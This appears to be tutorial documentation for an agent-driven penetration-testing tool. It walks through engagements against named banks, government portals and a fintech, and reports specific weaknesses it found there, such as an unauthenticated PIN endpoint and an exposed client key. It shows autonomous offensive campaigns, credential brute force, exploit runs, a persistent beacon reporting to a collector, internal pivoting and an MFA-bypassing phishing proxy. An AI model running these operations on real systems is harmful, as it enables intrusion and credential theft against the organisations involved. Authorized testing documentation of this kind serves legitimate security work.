# Tutorials

Six complete scenarios, written as step-by-step guides with the actual
commands. Each one is drawn from a real engagement run with this binary —
the outcomes quoted are real. Adapt targets, scopes, and engagement
references to your own authorizations.

> Every scenario assumes: Lantern built and configured
> ([Getting Started](getting-started.md)), and an engagement reference from
> your authorization paperwork. Where a scenario uses active testing, the
> `--offensive` gate is stated — never implied.

## 1. Bank-sector engagement (multi-target, overnight)

**Scenario:** you hold authorizations for several banks' internet-facing
estates and need coverage by morning. This mirrors the Tanzania sector
assessment (7 targets) and the FinBank/NIC engagement.

**Step 1 — declare the engagement.**

```sh
lantern engagement init finbank --scope "finbank.bi, www.finbank.bi"
lantern engagement init nic --scope "nic-bank.com, www.nic-bank.com"
```

**Step 2 — recon each apex by hand first.** One pass to size the estate:

```sh
lantern probe http finbank.bi --scope finbank.bi
lantern probe tls finbank.bi --scope finbank.bi
lantern probe ports 154.117.212.147 --scope 154.117.212.147
```

The real results: finbank.bi's apex *is* its Exchange server (`/` 302 →
OWA), and 154.117.212.146 answers with PRTG on :8443.

**Step 3 — the overnight fleet.**

```sh
lantern fleet new tz-banks \
    --targets "www.pbzbank.co.tz,azaniabank.co.tz,www.nic-bank.com,www.ubatanzania.com" \
    --scope "pbzbank.co.tz, azaniabank.co.tz, nic-bank.com, ubatanzania.com" \
    --offensive --max-total-requests 120
lantern fleet run tz-banks --parallel 2
```

**Step 4 — the identity layer in the morning.** When the doors held (230
credential attempts, 0 valid), the letterhead was the finding:

```json
{"tool": "spoof_audit", "input": {"domain": "nic-bank.com"}}
```

That audit found the duplicate-SPF → PermError case: the bank wrote `-all`
but neither policy is enforced. Top finding of the engagement.

**Step 5 — consolidate.**

```sh
lantern fleet report tz-banks
lantern draft finbank
```

**What you'll have by morning:** per-target reports, a portfolio-wide
finding (missing CSP everywhere), and the honest negatives that prove the
auth surfaces held.

## 2. National CERT watch (continuous surface monitoring)

**Scenario:** watch a government estate for regressions and new exposure,
week over week.

**Step 1 — baseline recon.**

```sh
lantern probe http www.tanzania.go.tz --scope tanzania.go.tz
lantern probe subdomains tanzania.go.tz --scope tanzania.go.tz
```

The baseline run harvested 85+ government subdomains from the portal's
homepage alone — those became the asset graph.

**Step 2 — snapshot and rank.**

```sh
lantern recon certwatch --manifest surface.json --live
lantern surface --file surface.json
```

**Step 3 — schedule the recurring campaign.**

```sh
lantern queue add --target www.tanzania.go.tz --scope tanzania.go.tz --autonomous
lantern daemon --interval 300
```

**Step 4 — diff each week.**

```sh
lantern diff --old week1.json --new week2.json
```

```
added (2):
  + 45.223.44.221:443 tls expired-cert
  + www.tanzania.go.tz/phpmyadmin exposed-basic-auth
removed (1):
  - app.halopesa.co.tz:443
```

**Step 5 — classify anything new.**

```sh
lantern classify "https://www.tanzania.go.tz/phpmyadmin"
```

```
auth-bypass, brute-force, misc
playbook: offensive-testing / WEB-APPLICATIONS.md
```

**The real baseline findings from this estate:** session cookies without
`Secure`/`SameSite` on the national portal, apex TLS hostname mismatch
(serves the `gws-vip.eganet.go.tz` cert), phpMyAdmin behind Basic auth, and
85+ subdomains worth watching. The weekly diff turns drift into tickets.

## 3. Mobile-bank assessment (fintech app + backend)

**Scenario:** a payments fintech ships an app and a rich web dashboard; the
API docs are absent. Modeled on the Honeycoin engagement.

**Step 1 — recon the estate, including what the edge hides.**

```sh
lantern probe subdomains honeycoin.app --scope honeycoin.app
```

CT data found the origins the Cloudflare+Sucuri edge hid: `pay.` direct to
AWS, `crypto.` and `api-v2.` direct to Heroku.

**Step 2 — read the client bundle.**

```json
{"tool": "js_analyze", "input": {"url": "https://pay.honeycoin.app/main-abc123.js"}}
```

The 654 KB bundle gave up the B2B route map (`/b2b/*`, `/v3/encrypt-pin`,
`/v3/decrypt-pin`, `/verify-2fa`) and the 126-character `BD_HANDSHAKE` AES
key shipped to every visitor.

**Step 3 — APK analysis.**

```json
{"tool": "rea_analyze", "input": {"action": "android", "path": "honeycoin.apk"}}
```

Goal list: API bases not in DNS, embedded keys, PIN/crypto schemes,
certificate pinning (which decides whether proxying will work).

**Step 4 — probe the discovered API surface.**

```json
{"tool": "http_request", "input": {"url": "https://api-v2.honeycoin.app/v3/encrypt-pin", "method": "POST", "body": "{}", "content_type": "application/json"}}
```

The real result: the crypto endpoints process input with **no
authentication** (400 validation, not 401), and malformed input leaks raw
Node exceptions. Unauthenticated `decrypt-pin` is a PIN-oracle design flaw.

**Step 5 — the autonomous campaign over the full surface.**

```sh
lantern "Assess honeycoin.app and its discovered API origins for TLS, session, and header weaknesses" \
    --scope "honeycoin.app" --offensive
```

Real campaign: 141 steps, 3 findings, 2/2 goals proven, 100 assets, 83
captured exchanges. No credentials recovered — the auth layer held, and the
report says so.

**Step 6 — turn RE into findings.**

```sh
lantern triage --file candidate.json
lantern chain --file findings.json
```

## 4. Incident-response replay (the down-site diagnosis)

**Scenario:** a government service is down and you need to know at which
layer, with evidence. Modeled on the `portal.nida.go.tz` diagnosis.

**Step 1 — one command answers "is it down, and where?"**

```sh
lantern diagnose portal.nida.go.tz --finding-title "Portal unreachable" --severity high
```

The tool walks DNS → TCP/80 → TCP/443 → TLS → HTTP, records each layer's
evidence with captured traffic ids, and produces a single layer verdict.
Real output: DNS resolved to `41.59.82.41`, TCP/80 and TCP/443 both timed
out, verdict **"No web listener"**, finding 61 bound to traffic 1304.

**Step 2 — if a beacon host is already deployed inside the estate, look
from there.**

```json
{"tool": "beacon_jobs", "input": {"action": "queue", "host": "hq-ops", "command": "curl -sS -o /dev/null -w '%{http_code}' http://portal.internal/"}}
```

**Step 3 — replay the whole incident trail for the writeup.**

```sh
lantern trace replay flw_...
lantern trace export flw_... --out incident.json
```

`trace replay` prints the evidence as a chronological timeline;
`trace export` writes a deterministic `lantern-trace/v1` document (flow
row, checkpoints, events, findings, traffic metadata) for the record.

**Step 4 — the availability finding is already stored**, bound to the DNS/
TCP/TLS evidence, so the report needs no reconstruction.

## 5. Red-team-as-a-service (the full kill chain)

**Scenario:** a written, scoped engagement across recon → exploitation →
persistence → report. This is the full product.

**Step 1 — authorization frame and scope discipline.**

```sh
lantern engagement init rt-client --scope "client.example, 203.0.113.0/24"
lantern scope import --file scope.json --name rt-client
```

**Step 2 — recon and surface ranking.**

```sh
lantern recon rt-client --manifest surface.json --live
lantern surface --file surface.json
```

**Step 3 — the offensive campaign.**

```sh
lantern run --target client.example --scope "client.example, 203.0.113.0/24" \
    --offensive --autonomous --workers 2 --rounds 4
```

**Step 4 — CVE verification where banners warrant it.**

```json
{"tool": "cve_match", "input": {"text": ["Server: nginx/1.8.1"]}}
{"tool": "exploit_run", "input": {"url": "https://client.example", "template": "nginx-range-7529"}}
```

Surface-aware matching keeps this cheap: 11 targeted requests instead of a
13,436-request template spam run (the measured 1,221× difference).

**Step 5 — lockout-safe credentials, only with named accounts.**

```json
{"tool": "form_brute", "input": {"url": "https://client.example/login", "users": ["audit_test"], "passwords": ["Password1"], "max_attempts_per_user": 2}}
```

**Step 6 — persistence, authorized and removable.**

```json
{"tool": "beacon_deploy", "input": {"authorization": "ERO-2026-XXX, operator approval in-session", "collector_url": "http://collector.lantern.local:7800", "interval_min": 15}}
```

Then the command channel and, if the internal segment warrants it, one-hop
relay:

```json
{"tool": "beacon_pivot", "input": {"action": "internal-scan", "host": "client-ws1", "cidr": "10.20.0.0/24"}}
```

**Step 7 — verify, chain, and report.**

```sh
lantern verify-findings --file findings.json --engagement rt-client
lantern chain --file findings.json
lantern draft rt-client
lantern metrics rt-client
```

**Step 8 — teardown.**

```sh
lantern-beacon uninstall
lantern audit validate-findings findings.json
```

## 6. Counter-fraud (identity and brand protection)

**Scenario:** a client is being impersonated; you need the spoofability
audit, the lookalike sweep, and an authorized simulation to measure
exposure. Modeled on the Uganda/NIC identity work.

**Step 1 — audit the client's own mail identity.**

```json
{"tool": "spoof_audit", "input": {"domain": "client.example"}}
```

**Step 2 — sweep for lookalikes.**

```sh
lantern probe http client-examples.com --scope client.example
```

(`dnstwist`, the domain-permutation tool, is the opt-in-profile host binary
for a systematic permutation sweep.)

**Step 3 — check the tenant angle.** The M365 verification-token story:
stale `MS=msXXXXXXXX` TXT records are takeover candidates. Verify-then-claim
— present the candidate to the operator, act only on their decision.

**Step 4 — measure real exposure with an authorized simulation.**

```json
{"tool": "phish_campaign", "input": {"authorization": "ERO-2026-XXX + operator approval", "brand": "Client", "test_mode": true}}
```

Deliver the link through the engagement's own channel; `phish_results`
reports submissions and opens. Optionally, proxy the real login page to
demonstrate the MFA ride-through:

```json
{"tool": "phish_proxy", "input": {"authorization": "ERO-2026-XXX + operator approval", "target_host": "mail.client.example", "proxy_hostname": "secure-client-login.example", "store_tokens": false}}
```

**Step 5 — the deliverable is the fix list.** From the real campaign:
enforce DMARC (`p=quarantine` → `reject`), publish `sp=`, dedupe the SPF
records, purge stale M365 verification tokens, add MTA-STS, roll MFA
number-matching. DNS records, not infrastructure — the cheapest
portfolio-wide hardening there is.
